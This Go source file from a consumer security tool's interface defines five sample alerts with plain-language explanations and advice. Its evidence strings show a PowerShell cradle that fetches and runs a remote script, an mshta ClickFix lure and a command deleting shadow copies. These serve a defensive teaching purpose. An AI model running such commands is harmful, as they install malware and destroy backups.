package ui

import (
	"fmt"
	"image/png"
	"os"
	"path/filepath"
	"time"

	"pawlice/rules"
)

// Samples are example alerts, one per mood, used by "demo" and "render".
func Samples() []*rules.Alert {
	now := time.Now()
	return demoAllow([]*rules.Alert{
		{ID: "1-1", Time: now, RuleID: "RUN-KEY", Level: 1, Score: 45, Mitre: "T1547.001", Source: "Registry watch",
			Title:    "A program signed up to start with Windows",
			Explain:  "Something added itself to the list of programs that launch every time you turn on your PC. Apps you just installed do this all the time, and so does malware that wants to survive a restart.",
			Advice:   "If you just installed something, you're fine. If not: Task Manager (Ctrl+Shift+Esc) > Startup apps, and disable what you don't recognise.",
			Evidence: `Discord = C:\Users\you\AppData\Local\Discord\Update.exe --processStart Discord.exe`,
			Fix:      &rules.Fix{Kind: "demo", Question: "Want me to remove it?"}},
		{ID: "1-2", Time: now, RuleID: "RMM", Level: 2, Score: 50, Mitre: "T1219", Source: "Sysmon",
			Title:    "A remote-control program just started",
			Explain:  "This program lets someone else see your screen and control your mouse and keyboard. Helpdesks use it, and so do phone scammers pretending to be 'Microsoft support' or your bank.",
			Advice:   "If someone who called or messaged you asked you to install or open this: hang up, it is a scam.",
			Evidence: `C:\Users\you\Downloads\AnyDesk.exe`},
		{ID: "1-3", Time: now, RuleID: "PS-CRADLE", Level: 3, Score: 84, Mitre: "T1059.001", Source: "PowerShell log",
			Title:    "A command downloaded code from the internet and ran it right away",
			Explain:  "A PowerShell command fetched instructions from a website and executed them without saving anything you could look at. It is the most common way malware gets in.",
			Advice:   "If you (or a tool you trust) did this on purpose, you can relax. If not, run a full scan with Windows Security.",
			Evidence: `powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"`,
			Also:     []string{"It also tried to stay unseen (hidden window)"},
			Fix:      &rules.Fix{Kind: "demo", Question: "Want me to stop it?"}},
		{ID: "1-4", Time: now, RuleID: "CF-LURE", Level: 4, Score: 99, Mitre: "T1204.004", Source: "Run box history",
			Title:    "This is the fake \"I'm not a robot\" trick!",
			Explain:  "This command pretends to be a CAPTCHA or a verification step, but it really downloads and runs a program on your PC. The trick is called ClickFix and it is used to steal passwords and crypto wallets.",
			Advice:   "Disconnect from the internet, run a full scan with Windows Security, then change your important passwords from another device.",
			Evidence: `mshta https://check.example.top/verify.hta # I am not a robot - reCAPTCHA Verification ID: 4821`,
			Fix:      &rules.Fix{Kind: "demo", Question: "Want me to stop it?"}},
		// the optional "pause until you answer": what a frozen program looks like
		{ID: "1-5", Time: now, RuleID: "RANSOM-BACKUP", Level: 4, Score: 96, Mitre: "T1490", Source: "Security log", Paused: true,
			Title:    "Something is deleting your backups!",
			Explain:  "A command is erasing the safety copies Windows keeps of your files. Ransomware does this first, so that you cannot get your files back after it has scrambled them.",
			Advice:   "If you did not do this yourself, say Yes. Then disconnect from the internet and run a full scan with Windows Security.",
			Evidence: `vssadmin delete shadows /all /quiet   started by C:\Users\you\Downloads\invoice.exe`,
			Also:     []string{"I put invoice.exe on pause: it cannot do anything until you answer."},
			Fix:      &rules.Fix{Kind: "demo", Question: "It is on pause. Stop it for good?"}},
	})
}

// RenderSamples writes preview pictures of every mood into dir.
func RenderSamples(dir string, scale float64) error {
	_ = os.MkdirAll(dir, 0o755)
	for i, a := range Samples() {
		sc := RenderAlert(a, 0, scale, 0)
		f, err := os.Create(filepath.Join(dir, fmt.Sprintf("alert%d.png", i+1)))
		if err != nil {
			return err
		}
		png.Encode(f, sc.Img)
		f.Close()
	}
	c := NewCanvas(4*CatW, CatH, scale)
	c.Clear(rgb(0xE9EEF5))
	for m := 1; m <= 4; m++ {
		DrawCat(c, float64(m-1)*CatW, 0, 1, m, m%2)
	}
	ic := NewCanvas(256, 256, 1)
	DrawCat(ic, -25*256.0/150, -12*256.0/150, 256.0/150, 1, 0)
	if fi, err := os.Create(filepath.Join(dir, "icon.png")); err == nil {
		png.Encode(fi, ic.Img)
		fi.Close()
	}
	f, err := os.Create(filepath.Join(dir, "moods.png"))
	if err != nil {
		return err
	}
	defer f.Close()
	return png.Encode(f, c.Img)
}
